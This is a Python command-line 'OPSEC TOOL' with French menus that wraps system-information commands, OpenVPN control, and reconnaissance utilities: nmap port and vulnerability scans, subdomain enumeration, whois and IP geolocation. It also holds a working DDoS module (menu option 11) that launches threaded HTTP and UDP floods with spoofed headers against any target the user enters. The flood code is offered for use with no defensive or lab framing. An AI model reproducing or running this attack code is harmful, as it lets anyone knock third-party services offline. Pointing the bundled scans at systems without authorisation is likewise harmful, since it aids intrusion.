#!/usr/bin/env python3

import os
import platform
import socket
import subprocess
import getpass
import threading
import random
import time
import sys

# ============================================================
# COLOR SETUP
# ============================================================
RESET = "\033[0m"
COLOR = "\033[37m"  # default white
COLOR_MAP = {
    "rouge": "\033[31m",
    "bleu": "\033[34m",
    "blanc": "\033[37m",
    "violet": "\033[35m",
    "cyan": "\033[36m",
    "jaune": "\033[33m",
    "orange": "\033[38;5;208m"
}

def colored(text):
    return f"{COLOR}{text}{RESET}"

def change_color():
    global COLOR
    print(colored("\n=== Changer la couleur ==="))
    for idx, (name, code) in enumerate(COLOR_MAP.items(), 1):
        preview = f"{code}{name}{RESET}"
        print(colored(f"{idx}. {preview}"))
    print(colored("0. Annuler"))
    choice = input(colored("Couleur > "))
    if choice.isdigit():
        idx = int(choice)
        if 1 <= idx <= len(COLOR_MAP):
            color_name = list(COLOR_MAP.keys())[idx-1]
            COLOR = COLOR_MAP[color_name]
            print(colored(f"Couleur changée en {color_name}."))
        elif choice == "0":
            pass
    else:
        print(colored("Choix invalide."))
    pause()

# ============================================================
# BANNER
# ============================================================
BANNER = r"""
   ____  ____  _____ ______  ______
  / __ \/ __ \/ ___// ____/ / ____/
 / / / / /_/ /\__ \/ __/   / /
/ /_/ / ____/___/ / /___  / /___
\____/_/    /____/_____/  \____/

          OPSEC TOOL
"""

# ============================================================
# UTILITIES
# ============================================================
def clear():
    os.system("clear")

def pause():
    input(colored("\n[ENTER] Continuer..."))

def check_tool(tool):
    """Vérifie si un outil est installé sur le système."""
    return subprocess.call(["which", tool], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL) == 0

# ============================================================
# EXISTING FUNCTIONS (system info etc.)
# ============================================================
def system_info():
    print(colored("\n=== Informations système ===\n"))
    print(colored(f"Utilisateur : {getpass.getuser()}"))
    print(colored(f"Hostname    : {socket.gethostname()}"))
    print(colored(f"OS          : {platform.platform()}"))

def users_logged():
    print(colored("\n=== Utilisateurs connectés ===\n"))
    subprocess.run(["who"])

def processes():
    print(colored("\n=== Processus ===\n"))
    subprocess.run(["ps", "aux"])

def network_connections():
    print(colored("\n=== Connexions réseau ===\n"))
    subprocess.run(["ss", "-tunap"])

def listening_ports():
    print(colored("\n=== Ports à l'écoute ===\n"))
    subprocess.run(["ss", "-tulpn"])

def disk_usage():
    print(colored("\n=== Espace disque ===\n"))
    subprocess.run(["df", "-h"])

def memory_usage():
    print(colored("\n=== Mémoire ===\n"))
    subprocess.run(["free", "-h"])

def dns_servers():
    print(colored("\n=== DNS ===\n"))
    try:
        with open("/etc/resolv.conf") as f:
            print(colored(f.read()))
    except Exception as e:
        print(colored(f"Erreur : {e}"))

def routing_table():
    print(colored("\n=== Table de routage ===\n"))
    subprocess.run(["ip", "route"])

def firewall_status():
    print(colored("\n=== Pare-feu ===\n"))
    subprocess.run(["iptables", "-L"])

# ============================================================
# DDoS MODULE
# ============================================================
STOP_DDOS = False

def random_string(length=12):
    return ''.join(random.choices("abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789", k=length))

def rand_ip():
    return f"{random.randint(1,255)}.{random.randint(0,255)}.{random.randint(0,255)}.{random.randint(0,255)}"

def http_flood(target_ip, target_port):
    global STOP_DDOS
    while not STOP_DDOS:
        try:
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.settimeout(2.0)
            sock.connect((target_ip, target_port))
            path = "/" + random_string(6)
            ua = random.choice([
                "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36",
                "Mozilla/5.0 (Linux; Android 11; SM-G991B) AppleWebKit/537.36",
                "Mozilla/5.0 (iPhone; CPU iPhone OS 15_0 like Mac OS X) AppleWebKit/605.1.15",
            ])
            payload = f"x={random_string(64)}&y={random_string(64)}"
            req = (
                f"GET {path}?{random_string(8)}={random_string(12)} HTTP/1.1\r\n"
                f"Host: {target_ip}:{target_port}\r\n"
                f"User-Agent: {ua}\r\n"
                f"Accept: */*\r\n"
                f"Connection: keep-alive\r\n"
                f"X-Forwarded-For: {rand_ip()}\r\n"
                f"Content-Length: {len(payload)}\r\n"
                f"\r\n{payload}\r\n"
            )
            for _ in range(100):
                if STOP_DDOS:
                    break
                sock.send(req.encode())
            sock.close()
            sock = None
            time.sleep(0.001)
        except:
            if sock:
                try:
                    sock.close()
                except:
                    pass
                sock = None
            time.sleep(0.01)

def udp_flood(target_ip, target_port):
    global STOP_DDOS
    try:
        sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        sock.setsockopt(socket.SOL_SOCKET, socket.SO_SNDBUF, 65536)
    except:
        return
    while not STOP_DDOS:
        try:
            payload = random_string(1024).encode()
            for _ in range(50):
                if STOP_DDOS:
                    break
                sock.sendto(payload, (target_ip, target_port))
            time.sleep(0.001)
        except:
            try:
                sock.close()
                sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
                sock.setsockopt(socket.SOL_SOCKET, socket.SO_SNDBUF, 65536)
            except:
                break

def ddos_attack():
    global STOP_DDOS
    target = input(colored("Cible (IP ou domaine) : "))
    port = int(input(colored("Port (ex: 80) : ")))
    threads = int(input(colored("Threads (100-2000) : ")))
    duration = int(input(colored("Durée (secondes) : ")))
    STOP_DDOS = False
    try:
        target_ip = socket.gethostbyname(target)
    except:
        print(colored("Impossible de résoudre la cible."))
        return
    print(colored(f"[DDoS] Attaque sur {target_ip}:{port} avec {threads} threads, durée {duration}s"))
    for i in range(threads // 2):
        t = threading.Thread(target=http_flood, args=(target_ip, port))
        t.daemon = True
        t.start()
        t2 = threading.Thread(target=udp_flood, args=(target_ip, port))
        t2.daemon = True
        t2.start()
    time.sleep(duration)
    STOP_DDOS = True
    print(colored("[DDoS] Attaque terminée."))

# ============================================================
# VPN MODULE
# ============================================================
def start_vpn():
    config = input(colored("Chemin du fichier .ovpn : "))
    print(colored("Lancement de OpenVPN en arrière‑plan..."))
    try:
        subprocess.Popen(["sudo", "openvpn", "--config", config, "--daemon"])
        print(colored("VPN démarré. Vérifiez avec 'ip a' ou 'curl ifconfig.me'"))
    except FileNotFoundError:
        print(colored("openvpn n'est pas installé. Installez avec: sudo apt install openvpn -y"))
    except Exception as e:
        print(colored(f"Erreur: {e}"))

def stop_vpn():
    print(colored("Arrêt de OpenVPN..."))
    try:
        subprocess.run(["sudo", "pkill", "openvpn"])
        print(colored("VPN arrêté."))
    except Exception as e:
        print(colored(f"Erreur: {e}"))

def vpn_status():
    print(colored("\n=== Statut VPN ===\n"))
    result = subprocess.run(["ip", "a", "show", "tun0"], capture_output=True, text=True)
    if result.returncode == 0:
        print(colored("VPN actif (interface tun0 présente)."))
        print(colored(result.stdout))
    else:
        print(colored("Aucun tunnel VPN actif (tun0 non trouvé)."))

# ============================================================
# NEW ADDITIONAL FUNCTIONS (scan, OSINT, etc.)
# ============================================================
def port_scan():
    target = input(colored("Cible (IP ou domaine) : "))
    print(colored(f"\n[Port Scan] Scanning {target}..."))
    if not check_tool("nmap"):
        print(colored("nmap n'est pas installé. Installez avec: sudo apt install nmap -y"))
        return
    subprocess.run(["sudo", "nmap", "-p-", target])

def ping_sweep():
    network = input(colored("Réseau (ex: 192.168.1) : "))
    print(colored(f"\n[Ping Sweep] Scanning {network}.0/24..."))
    if not check_tool("nmap"):
        print(colored("nmap n'est pas installé."))
        return
    subprocess.run(["nmap", "-sn", f"{network}.0/24"])

def vuln_scan():
    target = input(colored("Cible (IP ou domaine) : "))
    print(colored(f"\n[Vuln Scan] Scanning {target} for known vulnerabilities..."))
    if not check_tool("nmap"):
        print(colored("nmap n'est pas installé."))
        return
    subprocess.run(["sudo", "nmap", "--script", "vuln", target])

def web_tech_scan():
    target = input(colored("URL (ex: example.com) : "))
    print(colored(f"\n[Web Tech] Detecting technologies on {target}..."))
    if not check_tool("whatweb"):
        print(colored("whatweb n'est pas installé. Installez avec: sudo apt install whatweb -y"))
        return
    subprocess.run(["whatweb", target])

def subdomain_scan():
    domain = input(colored("Domaine (ex: example.com) : "))
    print(colored(f"\n[Subdomain] Searching subdomains for {domain}..."))
    if not check_tool("sublist3r"):
        print(colored("sublist3r n'est pas installé. Installez avec: sudo apt install sublist3r -y"))
        return
    subprocess.run(["sublist3r", "-d", domain])

def whois_lookup():
    target = input(colored("Domaine ou IP : "))
    print(colored(f"\n[WHOIS] Querying {target}..."))
    if not check_tool("whois"):
        print(colored("whois n'est pas installé. Installez avec: sudo apt install whois -y"))
        return
    subprocess.run(["whois", target])

def ip_geoloc():
    ip = input(colored("Adresse IP : "))
    print(colored(f"\n[Geolocation] Locating {ip}..."))
    try:
        import requests
        r = requests.get(f"http://ip-api.com/json/{ip}")
        data = r.json()
        if data.get('status') == 'success':
            print(colored(f"IP: {data['query']}"))
            print(colored(f"Pays: {data['country']}"))
            print(colored(f"Région: {data['regionName']}"))
            print(colored(f"Ville: {data['city']}"))
            print(colored(f"ISP: {data['isp']}"))
            print(colored(f"Coordonnées: {data['lat']}, {data['lon']}"))
        else:
            print(colored("Erreur de géolocalisation."))
    except ImportError:
        print(colored("Module 'requests' non installé. Installez avec: pip install requests"))
    except Exception as e:
        print(colored(f"Erreur: {e}"))

def traceroute_cmd():
    target = input(colored("Cible (IP ou domaine) : "))
    print(colored(f"\n[Traceroute] Tracing route to {target}..."))
    if not check_tool("traceroute"):
        print(colored("traceroute n'est pas installé. Installez avec: sudo apt install traceroute -y"))
        return
    subprocess.run(["traceroute", target])

# ============================================================
# MENU
# ============================================================
def menu():
    while True:
        clear()
        print(colored(BANNER))

        print(colored("[1]  Informations système"))
        print(colored("[2]  Utilisateurs connectés"))
        print(colored("[3]  Processus"))
        print(colored("[4]  Connexions réseau"))
        print(colored("[5]  Ports à l'écoute"))
        print(colored("[6]  Espace disque"))
        print(colored("[7]  Utilisation mémoire"))
        print(colored("[8]  DNS"))
        print(colored("[9]  Table de routage"))
        print(colored("[10] État du pare-feu"))
        print(colored("[11] DDoS attack (HTTP+UDP flood)"))
        print(colored("[12] Démarrer VPN (OpenVPN)"))
        print(colored("[13] Arrêter VPN"))
        print(colored("[14] Statut VPN"))
        print(colored("[15] Changer la couleur"))
        print(colored("[16] Port scan (nmap -p-)"))
        print(colored("[17] Ping sweep (réseau local)"))
        print(colored("[18] Scan vulnérabilités (nmap --script vuln)"))
        print(colored("[19] Analyse technologie web (whatweb)"))
        print(colored("[20] Recherche sous-domaines (sublist3r)"))
        print(colored("[21] WHOIS"))
        print(colored("[22] Géolocalisation IP"))
        print(colored("[23] Traceroute"))
        print(colored("[0]  Quitter"))

        choice = input(colored("\nOPSEC > "))

        clear()

        if choice == "1":
            system_info()
        elif choice == "2":
            users_logged()
        elif choice == "3":
            processes()
        elif choice == "4":
            network_connections()
        elif choice == "5":
            listening_ports()
        elif choice == "6":
            disk_usage()
        elif choice == "7":
            memory_usage()
        elif choice == "8":
            dns_servers()
        elif choice == "9":
            routing_table()
        elif choice == "10":
            firewall_status()
        elif choice == "11":
            ddos_attack()
        elif choice == "12":
            start_vpn()
        elif choice == "13":
            stop_vpn()
        elif choice == "14":
            vpn_status()
        elif choice == "15":
            change_color()
        elif choice == "16":
            port_scan()
        elif choice == "17":
            ping_sweep()
        elif choice == "18":
            vuln_scan()
        elif choice == "19":
            web_tech_scan()
        elif choice == "20":
            subdomain_scan()
        elif choice == "21":
            whois_lookup()
        elif choice == "22":
            ip_geoloc()
        elif choice == "23":
            traceroute_cmd()
        elif choice == "0":
            print(colored("Bye."))
            break
        else:
            print(colored("Option invalide."))

        pause()

if __name__ == "__main__":
    menu()
